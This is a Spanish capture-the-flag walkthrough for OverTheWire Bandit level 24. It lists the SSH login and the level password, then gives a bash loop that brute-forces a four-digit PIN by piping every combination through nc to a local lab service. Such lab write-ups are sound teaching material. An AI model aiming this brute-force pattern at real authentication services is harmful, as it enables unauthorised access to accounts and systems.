-----

Pasamos al siguiente nivel (nivel 24), este es el comando para iniciar sesión:

```bash
ssh bandit24@bandit.labs.overthewire.org -p 2220
```

La contraseña para iniciar sesión es:  **hVQMk3lJNsmQ7VF3ubyrNNBom7BOgVXv**

Empezamos creando un directorio temporal de trabajo para poder hacer cosas sin reestricción de permisos:

![[Bandit - Levels/Level 24/1.jpg]]

En este nivel hay que adivinar una combinación de 4 números para obtener la contraseña, así que usaremos un código que hará un ataque de fuerza bruta hasta que encuentre con la contraseña correcta:

```bash
#!/bin/bash

bandit24=hVQMk3lJNsmQ7VF3ubyrNNBom7BOgVXv

for pin in {0000..9999}; do
		echo "$bandit24 $pin"
done | nc localhost 30002
```

Le damos máximos permisos posible y ejecutamos el código:

![[Bandit - Levels/Level 24/2.jpg]]

Al final, veremos la contraseña al terminar:

![[Bandit - Levels/Level 24/3.jpg]]